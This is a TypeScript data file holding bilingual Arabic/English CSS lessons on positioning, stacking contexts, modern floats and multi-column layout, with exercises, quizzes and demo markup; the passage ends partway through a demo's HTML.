import type { CourseLesson } from "@/data/course-types";

export const cssUnit3Part2: CourseLesson[] = [
  {
    slug: "positioning-floats",
    titleAr:
      "التموضع (`Position`) وسياقات التكديس (`Stacking Context`) والتعويم الحديث (`Float`)",
    titleEn:
      "Positioning, Containing Blocks, Stacking Contexts, and modern Floats",
    summaryAr:
      "فهم خوارزمية التموضع الكاملة في CSS: القيم الخمس (`static`, `relative`, `absolute`, `fixed`, `sticky`)، قواعد الكتلة الحاوية (`Containing Block`) وفخ `transform`/`filter` مع `position: fixed`، خصائص `inset` المنطقية، سياقات التكديس و`isolation: isolate`، والوظيفة التحريرية الوحيدة الباقية لـ`float` و`shape-outside`.",
    summaryEn:
      "Master CSS positioning mechanics: all five `position` modes (`static`, `relative`, `absolute`, `fixed`, `sticky`), Containing Block rules and the `transform`/`filter` trap on `position: fixed`, logical `inset`, Stacking Contexts & `isolation: isolate`, and the modern editorial use of `float` + `shape-outside`.",
    duration: "70 دقيقة",
    source:
      "https://developer.mozilla.org/en-US/docs/Learn_web_development/Core/CSS_layout/Positioning",
    prerequisitesAr: [
      "فهم التدفق الطبيعي (`Normal Flow`) و`overflow: clip` والخصائص المنطقية.",
    ],
    prerequisitesEn: [
      "Understanding of Normal Flow, `overflow: clip`, and CSS Logical Properties.",
    ],
    objectivesAr: [
      "التمييز الدقيق بين سلوك القيم الخمس لخاصية `position` وأثر كل منها على التدفق الطبيعي.",
      "تحديد **الكتلة الحاوية (`Containing Block`)** لكل من `absolute` و`fixed`، وشرح لماذا يلتقط `transform` أو `filter` العناصر `fixed` داخله!",
      "ضبط الترتيب العمقي (`z-index`) بوعي تام عبر **سياق التكديس (`Stacking Context`)** وعزل المكوّنات بـ`isolation: isolate`.",
      "حصر استخدام `float: inline-start` و`shape-outside` في التفاف النص الصحفي حول الصور مع ترك تخطيط الصفحة لـGrid وFlexbox.",
    ],
    objectivesEn: [
      "Distinguish all five `position` values and their impact on Normal Flow.",
      "Identify the **Containing Block** for `absolute` and `fixed` elements, including why `transform`/`filter` on an ancestor traps `position: fixed`.",
      "Control Z-order deterministically with **Stacking Contexts** and `isolation: isolate`.",
      "Reserve `float: inline-start` + `shape-outside` strictly for editorial text wrapping—never full-page grids.",
    ],
    explanationAr: [],
    explanationEn: [],
    sections: [
      {
        title: {
          ar: "قيم `position` الخمس وقواعد الكتلة الحاوية (`Containing Block`) وفخ `fixed`",
          en: "The five `position` modes, Containing Blocks, and the `position: fixed` trap",
        },
        paragraphs: {
          ar: [
            "افتراضيًا يتبع كل عنصر **التدفق الطبيعي (`position: static`)** ولا يستجيب لـ`inset` أو `z-index`. أما **`position: relative`** فيبقي مكان العنصر محجوزًا في التدفق الطبيعي ويزيح رسمه نسبيًا عن موضعه الأصلي، والأهم أنه **ينشئ كتلة حاوية (`Containing Block`)** لأبنائه من نوع `absolute`. أما **`position: absolute`** فيُخرج العنصر تمامًا من التدفق (كأنه لا يشغل مساحة) ويتموضع نسبةً إلى **أقرب سلف متموضع** (أي سلف يحمل `position` غير `static`، وإلا فإلى الكتلة الحاوية الأولية للمستند).",
            "المفاجأة التي تصدم حتى المطوّرين ذوي الخبرة تتعلق بـ**`position: fixed`**: يُشاع أن `fixed` يتموضع دائمًا نسبةً إلى نافذة العرض (`Viewport`)، لكن مواصفة W3C تنصّ على استثناء حاسم! إذا كان لأي سلف من أسلافه قيمة غير `none` لـ**`transform` أو `filter` أو `backdrop-filter` أو `perspective` أو `contain: paint/layout` أو `will-change: transform`**، فإن ذلك السلف يصبح هو الكتلة الحاوية للـ`fixed` فينحبس الشريط الثابت أو النافذة الحوارية داخله بدلًا من الشاشة!",
            "وأخيرًا يجمع **`position: sticky`** بين التدفق الطبيعي والالتصاق الذكي: يبقى في مكانه الطبيعي حتى يبلغ حد التمرير المحدد (مثل `inset-block-start: 0`) ثم يلتصق **بحدود حاويته الأب** فقط — وتذكّر الشرطين الذهبيين لعمله: (1) وجود إزاحة واحدة على الأقل (`inset-block-start` أو `top`)، و(2) ألّا يكون لأي سلف `overflow: hidden/auto/scroll` يعترضه (استخدم `overflow: clip` إن احتجت قصًّا!).",
          ],
          en: [
            "Elements default to **`position: static`** (Normal Flow; `inset` and `z-index` are ignored). **`position: relative`** preserves the element's slot in flow while offsetting its visual paint—and establishes a **Containing Block** for `absolute` descendants. **`position: absolute`** removes the box from Normal Flow entirely and anchors it via logical **`inset`** (`inset-block-start`, `inset-inline-end`) to its nearest non-`static` ancestor (or the initial containing block).",
            "Here is a classic senior-level spec subtlety about **`position: fixed`**: it attaches to the viewport *unless* any ancestor defines a non-`none` **`transform`, `filter`, `backdrop-filter`, `perspective`, `contain: paint/layout`, or `will-change: transform`**—in which case that ancestor traps the `fixed` element as its containing block!",
            "**`position: sticky`** blends flow and pinning: it scrolls naturally until hitting its threshold (e.g., `inset-block-start: 0`), then sticks within its parent container's bounds—provided at least one `inset` offset is declared and no ancestor breaks it with `overflow: hidden/auto` (use `overflow: clip` instead).",
          ],
        },
        table: {
          title: {
            ar: "ملخص قيم `position` الخمس وسلوكها في التدفق",
            en: "Summary of the five `position` modes",
          },
          headers: {
            ar: [
              "القيمة",
              "يبقى في التدفق الطبيعي؟",
              "المرجع (`Containing Block`)",
              "استخدام شائع",
            ],
            en: [
              "Value",
              "Stays in Normal Flow?",
              "Containing Block reference",
              "Common use case",
            ],
          },
          rows: [
            {
              cellsAr: [
                "`static`",
                "نعم",
                "الافتراضي (يتجاهل `inset` و`z-index`).",
                "معظم عناصر الصفحة.",
              ],
              cellsEn: [
                "`static`",
                "Yes",
                "Default (`inset`/`z-index` inactive).",
                "Most page elements.",
              ],
            },
            {
              cellsAr: [
                "`relative`",
                "نعم (مساحته محفوظة)",
                "موضعه الأصلي في التدفق.",
                "إنشاء مرجع لشارة `absolute` أو تفعيل `z-index`.",
              ],
              cellsEn: [
                "`relative`",
                "Yes (space preserved)",
                "Its own normal-flow position.",
                "Anchor for `absolute` badges or enabling `z-index`.",
              ],
            },
            {
              cellsAr: [
                "`absolute`",
                "لا (يخرج من التدفق)",
                "أقرب سلف غير `static`.",
                "شارات الزوايا، القوائم المنسدلة، التلميحات.",
              ],
              cellsEn: [
                "`absolute`",
                "No (out of flow)",
                "Nearest positioned ancestor.",
                "Corner badges, popovers, tooltips.",
              ],
            },
            {
              cellsAr: [
                "`fixed`",
                "لا",
                "نافذة العرض (ما لم يحتجزه سلف بـ`transform`/`filter`).",
                "أزرار المساعدة الثابتة، أشرطة التنبيه، النوافذ الحوارية (`<dialog>`).",
              ],
              cellsEn: [
                "`fixed`",
                "No",
                "Viewport (unless trapped by `transform`/`filter`).",
                "Floating actions, toast regions, fixed headers.",
              ],
            },
            {
              cellsAr: [
                "`sticky`",
                "نعم",
                "أقرب حاوية تمرير ضمن حدود الأب.",
                "رؤوس الجداول، فهرس الدروس الجانبي، أشرطة التنقل.",
              ],
              cellsEn: [
                "`sticky`",
                "Yes",
                "Nearest scrollport, bounded by parent.",
                "Table headers, sticky sidebars, section headings.",
              ],
            },
          ],
        },
      },
      {
        title: {
          ar: "سياقات التكديس (`Stacking Context`) و`isolation: isolate`، ودور `float` الوحيد اليوم",
          en: "Stacking Contexts, `isolation: isolate`, and the sole modern role of `float`",
        },
        paragraphs: {
          ar: [
            "إذا أردت ألّا تتسرب قيم `z-index` الداخلية لمكوّن بطاقة (مثل `z-index: 1` لطبقة التظليل و`z-index: 2` للشارة) وتصطدم بقائمة شريط التنقل العليا في الصفحة، أضف قاعدة واحدة ذهبية على جذر المكوّن: **`isolation: isolate;`**. هذه الخاصية تُنشئ **سياق تكديس معزولًا (`Stacking Context`)** دون أي أثر جانبي على `position` أو `opacity` أو `transform`، فتظل جميع أرقام `z-index` الصغيرة (`1, 2, 3`) محبوسة بأمان داخل المكوّن!",
            "أما **`float`** فكانت في حقبة 2005–2015 تُساء معاملتها لبناء تخطيطات الصفحات الكاملة مع حيل `clearfix`؛ اليوم حلّت **Flexbox وCSS Grid** محلها نهائيًا في التخطيط. وبقيت لـ`float` وظيفة تحريرية أصيلة وجميلة واحدة فقط: **التفاف النص الصحفي حول صورة أو اقتباس جانبي** باستخدام القيم المنطقية **`float: inline-start;`** (لعملها تلقائيًا في RTL وLTR)، مع **`shape-outside: circle(50%)`** لجعل السطور تنحني بأناقة حول الصور الدائرية!",
          ],
          en: [
            "To prevent internal component `z-index` layers (e.g., `z-index: 1` overlay, `z-index: 2` badge) from colliding with global navbars or modals, add **`isolation: isolate;`** to the component root. It spawns a clean **Stacking Context** with zero side effects on `position`, `opacity`, or `transform`, keeping small local `z-index` integers safely encapsulated.",
            "As for **`float`**, Flexbox and CSS Grid have completely retired float-based page layouts and `clearfix` hacks. `float` now returns to its original editorial superpower: **wrapping magazine prose around an image or pull-quote** using logical **`float: inline-start;`** paired with **`shape-outside: circle(50%)`** and `display: flow-root` on the parent.",
          ],
        },
        code: {
          language: "CSS",
          snippet: `.media-card {
  position: relative;
  isolation: isolate; /* يعزل كل z-index داخل البطاقة عن بقية الصفحة! */
}

.media-card__badge {
  position: absolute;
  inset-block-start: 0.75rem;
  inset-inline-end: 0.75rem;
  z-index: 2;
}

/* الاستخدام الحديث الوحيد لـ float: التفاف النص حول صورة دائرية */
.editorial-figure {
  float: inline-start;
  inline-size: 6rem;
  aspect-ratio: 1;
  border-radius: 50%;
  shape-outside: circle(50%);
  margin-inline-end: 1rem;
  margin-block-end: 0.5rem;
}`,
          expectedOutput: "شارة في زاوية البطاقة العليا (نهاية الاتجاه) فوق المحتوى\nصورة دائرية 6rem يلتف النص حولها على شكل دائرة",
          explanation: {
            ar: "`isolation: isolate` يحمي الصفحة من صراعات `z-index`، بينما `float: inline-start` مع `shape-outside` يقدّم التفافًا تحريريًا متوافقًا مع RTL وLTR.",
            en: "`isolation: isolate` encapsulates component `z-index` stacks cleanly, while `float: inline-start` + `shape-outside` enables editorial wrapping in both RTL and LTR.",
          },
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "وضع `transform: translateZ(0)` أو `filter` على حاوية تضم نافذة حوارية `position: fixed`",
          en: "Applying `transform` or `filter` on an ancestor wrapping a `position: fixed` modal",
        },
        body: {
          ar: "سيؤدي ذلك إلى احتجاز النافذة الحوارية داخل تلك الحاوية بدل تغطية الشاشة كلها! اعرض النوافذ الحوارية باستخدام العنصر الأصلي **`<dialog>`** (الذي يُصيّر في **Top Layer** فوق كل `z-index` وكل `transform` في الصفحة!).",
          en: "That ancestor traps the `fixed` modal inside itself instead of the viewport. Prefer native **`<dialog>`** with `showModal()`, which renders in the browser's **Top Layer** above every `z-index` and `transform`!",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين عملي: بطاقة معزولة بـ`isolation: isolate` والتفاف نص دائري بـ`shape-outside`",
          en: "Hands-on exercise: build an isolated positioned card with editorial `shape-outside` wrap",
        },
        prompt: {
          ar: "أنشئ بطاقة سيرة ذاتية تحمل `position: relative` و`isolation: isolate` و`display: flow-root`، وضع في زاويتها شارة متموضعة منطقيًا (`inset-block-start`, `inset-inline-end`)، وبداخلها دائرة شخصية عائمة بـ`float: inline-start` و`shape-outside: circle(50%)` يلتف حولها النص بأناقة.",
          en: "Build a bio card with `position: relative`, `isolation: isolate`, and `display: flow-root`, a logically placed corner badge (`inset-*`), and a circular floated avatar (`float: inline-start` + `shape-outside: circle(50%)`) with prose flowing around its curve.",
        },
        requirements: {
          ar: [
            "تطبيق `isolation: isolate` و`display: flow-root` على البطاقة.",
            "تموضع الشارة بالخصائص المنطقية `inset-block-start` و`inset-inline-end`.",
            "استخدام `float: inline-start` مع `shape-outside: circle(50%)` للصورة الدائرية.",
          ],
          en: [
            "Apply `isolation: isolate` and `display: flow-root` to the card.",
            "Position the badge logically with `inset-block-start` and `inset-inline-end`.",
            "Combine `float: inline-start` with `shape-outside: circle(50%)` on the circular avatar.",
          ],
        },
        hint: {
          ar: "`display: flow-root` على البطاقة يمنع الدائرة العائمة من الخروج خارج حدود البطاقة إذا كان النص قصيرًا.",
          en: "`display: flow-root` on the card ensures short text never lets the floated circle spill outside the card border.",
        },
        solution: {
          language: "CSS",
          code: `.bio-card {\n  position: relative;\n  isolation: isolate;\n  display: flow-root;\n  padding: 1.25rem;\n  border: 1px solid #cbd5e1;\n  border-radius: 0.75rem;\n}\n.bio-badge {\n  position: absolute;\n  inset-block-start: 0.75rem;\n  inset-inline-end: 0.75rem;\n  z-index: 2;\n}\n.bio-avatar {\n  float: inline-start;\n  inline-size: 5.5rem;\n  aspect-ratio: 1;\n  border-radius: 50%;\n  shape-outside: circle(50%);\n  margin-inline-end: 1rem;\n  margin-block-end: 0.25rem;\n}`,
          explanation: {
            ar: "مكوّن متكامل يجمع عزل التكديس والاحتواء النظيف للـfloat والتموضع المنطقي الداعم لـRTL وLTR.",
            en: "Combines clean stacking isolation, `flow-root` float containment, and RTL/LTR logical placement.",
          },
        },
      },
    ],
    takeawaysAr: [
      "استخدم `position` للشارات والأشرطة الملتصقة والطبقات، واترك التخطيط العام لـFlexbox وGrid.",
      "انتبه لفخ `transform`/`filter` الذي يحتجز `position: fixed` داخل السلف بدل منفذ العرض.",
      "أضف `isolation: isolate` على جذور المكوّنات لعزل `z-index` ومنع تضخم الأرقام.",
      "استخدم `float: inline-start` + `shape-outside` فقط للالتفاف النصي التحريري مع `display: flow-root` للاحتواء.",
    ],
    takeawaysEn: [
      "Use `position` for overlays, badges, and sticky headers—use Grid/Flexbox for page layout.",
      "Remember that `transform`/`filter` on an ancestor traps `position: fixed` descendants.",
      "Put `isolation: isolate` on component roots to keep local `z-index` stacks self-contained.",
      "Limit `float: inline-start` + `shape-outside` to editorial prose wrapping, contained by `display: flow-root`.",
    ],
    glossary: [
      {
        term: "Containing Block",
        definition: {
          ar: "الصندوق المرجعي الذي تُحسب منه النسب المئوية وإزاحات `inset` للعنصر المتموضع.",
          en: "The reference rectangle from which a positioned element's `inset` offsets and percentage sizes resolve.",
        },
      },
      {
        term: "isolation: isolate",
        definition: {
          ar: "خاصية تُنشئ سياق تكديس جديدًا (`Stacking Context`) لعزل `z-index` الداخلي للمكوّن دون أي آثار جانبية.",
          en: "Creates a fresh Stacking Context to scope local `z-index` values without layout or paint side effects.",
        },
      },
    ],
    code: `<style>
  .pos-lab {
    font-family: system-ui, sans-serif;
    color: #0f172a;
  }
  .editorial-card {
    position: relative;
    isolation: isolate;
    display: flow-root;
    max-inline-size: 36rem;
    padding: 1.25rem;
    border: 1px solid #cbd5e1;
    border-radius: 0.85rem;
    background: #ffffff;
    line-height: 1.85;
  }
  .corner-tag {
    position: absolute;
    inset-block-start: 0.75rem;
    inset-inline-end: 0.75rem;
    z-index: 2;
    padding: 0.2rem 0.65rem;
    border-radius: 999px;
    background: #1d4ed8;
    color: #ffffff;
    font-size: 0.78rem;
    font-weight: 700;
  }
  .round-float {
    float: inline-start;
    inline-size: 5.5rem;
    aspect-ratio: 1;
    border-radius: 50%;
    shape-outside: circle(50%);
    margin-inline-end: 1rem;
    margin-block-end: 0.35rem;
    display: grid;
    place-items: center;
    background: linear-gradient(135deg, #1d4ed8, #0284c7);
    color: #ffffff;
    font-weight: 800;
  }
</style>

<div class="pos-lab">
  <article class="editorial-card">
    <span class="corner-tag">absolute + inset</span>
    <div class="round-float">CSS</div>
    <h3 style="margin:0 0 0.4rem;">الاستخدام التحريري الحديث لـ <code>float</code></h3>
    <p style="margin:0; color:#334155;">لاحظ كيف تنحني سطور الفقرة حول محيط الدائرة بفضل <code>float: inline-start</code> مع <code>shape-outside: circle(50%)</code>، بينما تحفظ <code>display: flow-root</code> حدود البطاقة وتمنع <code>isolation: isolate</code> تسرّب <code>z-index</code> للخارج.</p>
  </article>
</div>`,
    quiz: [
      {
        questionAr:
          "لماذا قد يفشل عنصر يحمل `position: fixed; inset-block-start: 0;` في الالتصاق بنافذة المتصفح ويظهر محبوسًا داخل بطاقة أب؟",
        questionEn:
          "Why can a `position: fixed; inset-block-start: 0;` element suddenly anchor inside a parent card instead of the browser viewport?",
        optionsAr: [
          "لأن المتصفح ألغى دعم `position: fixed`.",
          "لأن أحد الأسلاف يحمل قيمة غير `none` لـ`transform` أو `filter` أو `perspective` فيصبح هو الكتلة الحاوية للـ`fixed`.",
          "بسبب استخدام `inset-block-start` بدل `top`.",
          "لأن العنصر داخل `<main>`.",
        ],
        optionsEn: [
          "Browsers deprecated `position: fixed`.",
          "An ancestor sets a non-`none` `transform`, `filter`, or `perspective`, turning that ancestor into the `fixed` element's Containing Block.",
          "Because `inset-block-start` does not work with `fixed`.",
          "Because it is nested inside `<main>`.",
        ],
        answer: 1,
        explanationAr:
          "طبقًا لمواصفة CSS Transforms، أي سلف يحمل `transform` أو `filter` ينشئ كتلة حاوية تلتقط جميع الأبناء من نوع `fixed`.",
        explanationEn:
          "Per the CSS Transforms spec, an ancestor with `transform` or `filter` becomes the containing block for `fixed` descendants.",
      },
      {
        questionAr:
          "ما أنظف خاصية لإنشاء سياق تكديس (`Stacking Context`) على جذر مكوّن لمنع تداخل قيم `z-index` الداخلية مع بقية الصفحة دون أي آثار جانبية؟",
        questionEn:
          "What is the cleanest side-effect-free property to create a Stacking Context on a component root so internal `z-index` values stay encapsulated?",
        optionsAr: [
          "`opacity: 0.99`",
          "`transform: scale(1)`",
          "`isolation: isolate`",
          "`z-index: 9999`",
        ],
        optionsEn: [
          "`opacity: 0.99`",
          "`transform: scale(1)`",
          "`isolation: isolate`",
          "`z-index: 9999`",
        ],
        answer: 2,
        explanationAr:
          "تُنشئ `isolation: isolate` سياق تكديس نقيًا دون الإضرار بالشفافية أو احتجاز `position: fixed` مثل `transform`.",
        explanationEn:
          "`isolation: isolate` spawns a Stacking Context cleanly without changing opacity or trapping `position: fixed` like `transform` does.",
      },
      {
        questionAr:
          "ما الاستخدام الوحيد الموصى به لخاصية `float` في CSS الحديثة؟",
        questionEn:
          "What is the only recommended use case for `float` in modern CSS?",
        optionsAr: [
          "بناء شريط التنقل الرئيسي وشبكة الأعمدة الكاملة للصفحة.",
          "التفاف النص التحريري حول صورة أو اقتباس جانبي (غالبًا مع `float: inline-start` و`shape-outside`).",
          "توسيط العناصر عموديًا داخل الشاشة.",
          "تثبيت الشريط العلوي أثناء التمرير.",
        ],
        optionsEn: [
          "Building full-page grids and navigation bars.",
          "Editorial text wrapping around an image or pull-quote (`float: inline-start` + `shape-outside`).",
          "Centering dialogs vertically.",
          "Pinning sticky headers.",
        ],
        answer: 1,
        explanationAr:
          "أصبحت Flexbox وCSS Grid المعيار لتخطيط الصفحات، بينما بقي `float` لوظيفته الأصلية في التفاف النصوص.",
        explanationEn:
          "Flexbox and Grid handle all structural layout; `float` remains ideal strictly for editorial text wrap.",
      },
      {
        questionAr:
          "ما الفرق بين `position: relative` و`position: absolute` تجاه المساحة الأصلية للعنصر في التدفق الطبيعي؟",
        questionEn:
          "How do `position: relative` and `position: absolute` differ regarding the element's original space in Normal Flow?",
        optionsAr: [
          "كلاهما يزيل العنصر من التدفق تمامًا.",
          "`relative` يحتفظ بمساحته الأصلية محجوزة في التدفق، بينما `absolute` يخرجه تمامًا فتتحرك العناصر المجاورة لملء مكانه.",
          "`absolute` يحتفظ بمساحته و`relative` يخرج من التدفق.",
          "لا يؤثر أي منهما في التدفق.",
        ],
        optionsEn: [
          "Both remove the element from Normal Flow.",
          "`relative` preserves its original flow space, whereas `absolute` removes it from flow so siblings close the gap.",
          "`absolute` preserves space while `relative` exits flow.",
          "Neither affects layout flow.",
        ],
        answer: 1,
        explanationAr:
          "الإزاحة على `relative` بصرية فقط فتبقى المساحة الأصلية محفوظة، على عكس `absolute` الذي يخرج من التدفق.",
        explanationEn:
          "`relative` keeps its flow footprint intact, whereas `absolute` leaves Normal Flow completely.",
      },
    ],
  },
  {
    slug: "multicolumn",
    titleAr:
      "تخطيط الأعمدة المتعددة (`CSS Multi-column`) وتجزئة التدفق التحريري",
    titleEn: "CSS Multi-column layout and editorial fragmentation",
    summaryAr:
      "توزيع المقالات الطويلة وفهارس المصطلحات وقوائم الروابط في أعمدة متدفقة تلقائيًا: الفرق بين `column-width` الاستجابية و`column-count`، الخطوط الفاصلة `column-rule`، العناوين الممتدة عبر كل الأعمدة `column-span: all`، حماية الكتل من الانشطار عبر `break-inside: avoid`، وقواعد الإتاحة وتجربة القراءة.",
    summaryEn:
      "Flow long prose, glossaries, and index lists smoothly across balanced columns: responsive `column-width` vs. `column-count`, `column-rule` dividers, full-span headings (`column-span: all`), fragmentation guards (`break-inside: avoid`), and reading UX limits.",
    duration: "65 دقيقة",
    source:
      "https://developer.mozilla.org/en-US/docs/Web/CSS/Guides/Multicol_layout",
    prerequisitesAr: ["فهم التدفق الطبيعي والوحدات النسبية (`rem`, `ch`)."],
    prerequisitesEn: [
      "Understanding of Normal Flow and relative units (`rem`, `ch`).",
    ],
    objectivesAr: [
      "التمييز بين `column-width` (المتجاوب تلقائيًا بلا `@media`) و`column-count` والاختصار `columns`.",
      "تنسيق المسافات والفواصل البصرية بين الأعمدة عبر `column-gap` و`column-rule`.",
      "منع انشطار البطاقات والعناوين عبر الأعمدة باستخدام `break-inside: avoid` و`break-after: avoid` وتمديد العناوين بـ`column-span: all`.",
      "تحديد متى يصلح Multi-column ومتى يضرّ تجربة القراءة (قاعدة منع التمرير الرأسي المتكرر صعودًا وهبوطًا).",
    ],
    objectivesEn: [
      "Distinguish intrinsically responsive `column-width` from fixed `column-count` and the `columns` shorthand.",
      "Style gutters and vertical rules using `column-gap` and `column-rule`.",
      "Prevent split cards and orphaned headings with `break-inside: avoid`, `break-after: avoid`, and `column-span: all`.",
      "Recognize Multi-column UX boundaries—avoiding tall columns that force readers to scroll up and down repeatedly.",
    ],
    explanationAr: [],
    explanationEn: [],
    sections: [
      {
        title: {
          ar: "كيف يتدفق المحتوى في Multi-column: `column-width` مقابل `column-count`",
          en: "How Multi-column flows content: `column-width` vs. `column-count`",
        },
        paragraphs: {
          ar: [
            "خلافًا لـCSS Grid الذي يضع كل عنصر في خلية منفصلة، يعامل **`CSS Multi-column Layout`** المحتوى كاملًا **كتيار نصي متصل** ينساب من أسفل العمود الأول إلى أعلى العمود الثاني تلقائيًا كما في الصحف والقواميس المطبوعة! لتفعيل الأعمدة بأسلوب متجاوب دون أي `@media`، فضّل **`column-width: 18rem`** (أو `columns: 3 16rem` التي تعني «بحد أقصى 3 أعمدة على ألّا يقل عرض العمود الواحد عن `16rem`»): على الهاتف ينكمش تلقائيًا إلى عمود واحد، وعلى الجهاز اللوحي إلى عمودين، وعلى الحاسوب إلى ثلاثة أعمدة!",
            "تتحكم **`column-gap`** في الفراغ بين الأعمدة، وترسم **`column-rule: 1px solid #cbd5e1`** خطًا عموديًا أنيقًا في منتصف الفراغ (لا يشغل مساحة تخطيطية مثل `outline`). ولجعل عنوان رئيسي أو تنبيه يمتد بعرض كل الأعمدة، أضف **`column-span: all;`**.",
          ],
          en: [
            "Unlike CSS Grid—which places discrete items into cells—**CSS Multi-column** treats inner content as a **continuous stream** flowing from the bottom of column 1 into the top of column 2 like a newspaper or glossary. Prefer **`column-width: 18rem`** (or shorthand `columns: 3 16rem`: at most 3 columns, each at least `16rem` wide) for automatic responsiveness with zero `@media` queries: 1 column on phones, 2 on tablets, 3 on desktops.",
            "Pair **`column-gap`** with **`column-rule: 1px solid #cbd5e1`** (a non-layout-shifting vertical divider), and span major section headings across every track with **`column-span: all;`**. ",
          ],
        },
      },
      {
        title: {
          ar: "التحكم في التجزئة (`break-inside: avoid`) والقاعدة الذهبية لتجربة القراءة على الويب",
          en: "Fragmentation control (`break-inside: avoid`) and web reading UX limits",
        },
        paragraphs: {
          ar: [
            "أكبر مشكلة بصرية في Multi-column هي **انشطار بطاقة أو اقتباس أو عنوان** بحيث يظهر العنوان في أسفل العمود الأول وفقرته في أعلى العمود الثاني! تحلّ مواصفة **CSS Fragmentation** ذلك عبر **`break-inside: avoid;`** على البطاقات والأشكال (لمنع انقسامها نصفين) و**`break-after: avoid;`** على العناوين (`h2, h3`) لإبقائها ملتصقة بأول فقرة تليها.",
            "وهناك قاعدة UX وإتاحة حاسمة يغفل عنها الكثيرون: **لا تستخدم Multi-column أبدًا لمقال طويل جدًا يتجاوز ارتفاع شاشة واحدة (`100vh`)!** تخيّل معاناة القارئ حين يمرّر للأسفل 1500px ليقرأ العمود الأول، ثم يضطر للصعود مجددًا إلى أعلى الصفحة لقراءة العمود الثاني! احصر استخدام Multi-column في **الكتل القصيرة المتوازنة** (مثل فهرس المصطلحات، قوائم الروابط في التذييل، بطاقات الملخصات القصيرة، أو مستندات الطباعة `@media print`).",
          ],
          en: [
            "A classic Multi-column flaw is splitting a figure or leaving a heading stranded at the bottom of column 1 while its paragraph starts column 2. Fix fragmentation with **`break-inside: avoid;`** on cards/callouts and **`break-after: avoid;`** on headings.",
            "Follow one ironclad web UX rule: **never set Multi-column on long articles taller than one viewport (`100vh`)!** Forcing readers to scroll down 1500px to finish column 1, then scroll all the way back up for column 2, is a major usability and accessibility failure. Reserve Multi-column for compact glossaries, footer link lists, short feature digests, and `@media print` stylesheets.",
          ],
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "استخدام `column-count: 3` ثابت بدون `column-width` على الشاشات الضيقة",
          en: "Declaring rigid `column-count: 3` without a minimum `column-width`",
        },
        body: {
          ar: "على هاتف عرضه `360px` ستنتج 3 أعمدة ضيقة بعرض `100px` لكل عمود غير صالحة للقراءة! اكتب `columns: 3 15rem;` لتضمن سقوطها لعمود واحد مريح تلقائيًا.",
          en: "On a `360px` phone, `column-count: 3` squeezes text into unreadable `100px` strips. Write `columns: 3 15rem;` so it collapses cleanly to 1 column.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين عملي: فهرس مصطلحات بأعمدة متجاوبة وعنوان ممتد محمي من الانشطار",
          en: "Hands-on exercise: build a responsive glossary with `column-span: all` and `break-inside: avoid`",
        },
        prompt: {
          ar: "صمّم فهرسًا من 6 مصطلحات تقنية داخل حاوية بـ`columns: 3 14rem` و`column-gap: 1.75rem` و`column-rule: 1px solid #cbd5e1`، مع عنوان رئيسي يحمل `column-span: all`، وحماية كل بطاقة مصطلح من الانقسام بـ`break-inside: avoid`.",
          en: "Style a 6-term glossary using `columns: 3 14rem`, `column-gap: 1.75rem`, `column-rule: 1px solid #cbd5e1`, a `column-span: all` title, and `break-inside: avoid` on every term item.",
        },
        requirements: {
          ar: [
            "استخدام `columns: 3 14rem` للاستجابة التلقائية دون `@media`.",
            "مدّ العنوان الرئيسي عبر جميع الأعمدة بـ`column-span: all`.",
            "منع انقسام عناصر المصطلحات عبر `break-inside: avoid`.",
          ],
          en: [
            "Use `columns: 3 14rem` for automatic breakpoint-free responsiveness.",
            "Span the heading across columns with `column-span: all`.",
            "Protect glossary entries from splitting via `break-inside: avoid`.",
          ],
        },
        hint: {
          ar: "لا تنسَ وضع `margin-block-end` على كل عنصر مع `break-inside: avoid` لضمان فراغ عمودي متناسق داخل كل عمود.",
          en: "Add `margin-block-end` alongside `break-inside: avoid` on each item for even vertical spacing inside columns.",
        },
        solution: {
          language: "CSS",
          code: `.glossary-cols {\n  columns: 3 14rem;\n  column-gap: 1.75rem;\n  column-rule: 1px solid #cbd5e1;\n}\n.glossary-cols h3 {\n  column-span: all;\n  margin-block: 0 1rem;\n}\n.term-item {\n  break-inside: avoid;\n  margin-block-end: 0.85rem;\n  padding: 0.75rem;\n  border-radius: 0.5rem;\n  background: #f8fafc;\n}`,
          explanation: {
            ar: "يتكيف الفهرس من 3 أعمدة إلى عمود واحد تلقائيًا، ولا ينقسم أي مصطلح بين عمودين.",
            en: "Adapts cleanly from 3 columns down to 1 with zero split glossary items.",
          },
        },
      },
    ],
    takeawaysAr: [
      "فضّل `columns: 3 15rem` (حد أقصى + عرض أدنى) على `column-count` الصلب لاستجابة طبيعية بلا `@media`.",
      "استخدم `column-span: all` للعناوين الممتدة و`break-inside: avoid` لمنع انشطار البطاقات.",
      "احصر Multi-column في الفهارس والملخصات القصيرة والطباعة؛ ولا تستخدمه لمقالات تتجاوز ارتفاع الشاشة.",
    ],
    takeawaysEn: [
      "Prefer `columns: 3 15rem` (max count + min width) over fixed `column-count`.",
      "Use `column-span: all` for full-width headings and `break-inside: avoid` to prevent split blocks.",
      "Reserve Multi-column for compact glossaries, digests, and print—never tall multi-viewport articles.",
    ],
    glossary: [
      {
        term: "CSS Fragmentation (`break-inside`)",
        definition: {
          ar: "قواعد تحكم كيفية انقسام العناصر عبر الأعمدة أو صفحات الطباعة (`avoid` يمنع شطر العنصر).",
          en: "Rules controlling how boxes break across columns or printed pages (`break-inside: avoid` keeps an element whole).",
        },
      },
      {
        term: "column-rule",
        definition: {
          ar: "خط فاصل يُرسم في منتصف `column-gap` بين الأعمدة دون التأثير في أبعادها.",
          en: "A vertical rule painted down the middle of `column-gap` without occupying layout space.",
        },
      },
    ],
    code: `<style>
  .multicol-demo {
    columns: 3 13rem;
    column-gap: 1.75rem;
    column-rule: 1px solid #cbd5e1;
    padding: 1.25rem;
    border: 1px solid #cbd5e1;
    border-radius: 0.75rem;
    background: #ffffff;
    font-family: system-ui, sans-serif;
  }
  .multicol-demo h3 {
    column-span: all;
    margin: 0 0 1rem;
    padding-block-end: 0.5rem;
    border-block-end: 2px solid #e2e8f0;
    color: #0f172a;
  }
  .term-card {
    break-inside: avoid;
    margin-block-end: 0.75rem;
    padding: 0.75rem;
    border-radius: 0.5rem;
    background: #f8fafc;
    border: 1px solid #e2e8f0;
  }
  .term-card strong { color: #1d4ed8; display: block; margin-block-end: 0.2rem; }
  .term-card p { margin: 0; font-size: 0.85rem; color: #334155; }
</style>

<section class="multicol-demo">
